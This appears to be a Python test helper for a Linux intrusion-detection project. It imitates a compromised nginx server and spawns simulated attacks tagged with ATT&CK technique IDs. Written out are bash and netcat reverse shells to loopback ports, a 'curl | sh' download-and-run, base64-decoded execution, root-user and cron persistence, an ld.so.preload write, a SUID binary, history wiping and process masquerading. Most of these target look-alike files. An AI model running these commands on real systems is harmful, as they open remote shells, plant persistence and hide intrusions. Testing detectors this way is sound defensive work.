# SPDX-License-Identifier: Apache-2.0
"""A stand-in web server for the attack simulations. Run it as a copy of the
python3 binary installed at /usr/sbin/nginx, so the kernel-resolved path is
nginx's. argv[1] picks the behaviour after a compromise."""
import os
import subprocess
import sys
import time

mode = sys.argv[1]
if mode == "revshell":
    subprocess.Popen(["bash", "-c", "bash -i >& /dev/tcp/127.0.0.1/4444 0>&1"])
elif mode == "payload":
    subprocess.Popen(["/tmp/payload", "300"])
elif mode == "rules":
    # Phase 1C baseline rules, one after another (tests/vm/71-rules.sh).
    import shutil
    subprocess.Popen(["sh", "-c", "rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 127.0.0.1 4444 >/tmp/f"])
    time.sleep(1)
    subprocess.Popen(["[kworker/0:7]", "300"], executable="/usr/bin/sleep")
    time.sleep(1)
    shutil.copy("/usr/bin/true", "/tmp/rb")
    subprocess.run(["chmod", "u+s", "/tmp/rb"])
    time.sleep(1)
    subprocess.run(["id"], stdout=subprocess.DEVNULL)
elif mode == "art":
    # An Atomic Red Team style subset (phase 2 exit), each technique as its
    # own child of the compromised server. Targets are harmless look-alikes
    # (/etc/ld.so.preload.art, /etc/passwd.art, /tmp/art/...): the rules
    # judge the command, the VM keeps working.
    import shutil
    shutil.copy("/usr/bin/sleep", "/tmp/xmrig")
    shutil.copy("/usr/bin/true", "/tmp/art-suid")
    steps = [
        ["bash", "-c", "bash -i >& /dev/tcp/127.0.0.1/4445 0>&1"],                      # T1059.004
        ["sh", "-c", "curl -s http://127.0.0.1:9/x | sh"],                               # T1105
        ["sh", "-c", "echo dHJ1ZQ== | base64 -d | sh"],                                  # T1027
        ["sh", "-c", "echo 'art:x:0:0::/:/bin/sh' >> /etc/passwd.art"],                  # T1136.001
        ["sh", "-c", "mkdir -p /tmp/art/.ssh; echo '# art' >> /tmp/art/.ssh/authorized_keys"],  # T1098.004
        ["sh", "-c", "echo '* * * * * root true' > /etc/cron.d/art-job"],                # T1053.003
        ["sh", "-c", "echo /tmp/x.so > /etc/ld.so.preload.art"],                         # T1574.006
        ["chmod", "u+s", "/tmp/art-suid"],                                                # T1548.001
        ["bash", "-c", "unset HISTFILE; history -c"],                                    # T1070.003
        ["/tmp/xmrig", "300"],                                                           # T1496
        ["[kworker/9:9]", "300"],                                                        # T1036.004
        ["sudo", "-n", "true"],                                                          # T1548.003
    ]
    for argv in steps:
        try:
            exe = "/usr/bin/sleep" if argv[0].startswith("[") else None
            subprocess.Popen(argv, executable=exe, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        except OSError:
            pass
        time.sleep(0.7)
elif mode == "idle":
    pass
elif mode == "serve":
    # Normal work: answer HTTP requests on loopback, start no programs.
    import http.server
    http.server.HTTPServer(("127.0.0.1", 8080), http.server.SimpleHTTPRequestHandler).serve_forever()
else:
    sys.exit(f"unknown mode {mode}")
while True:
    time.sleep(1)
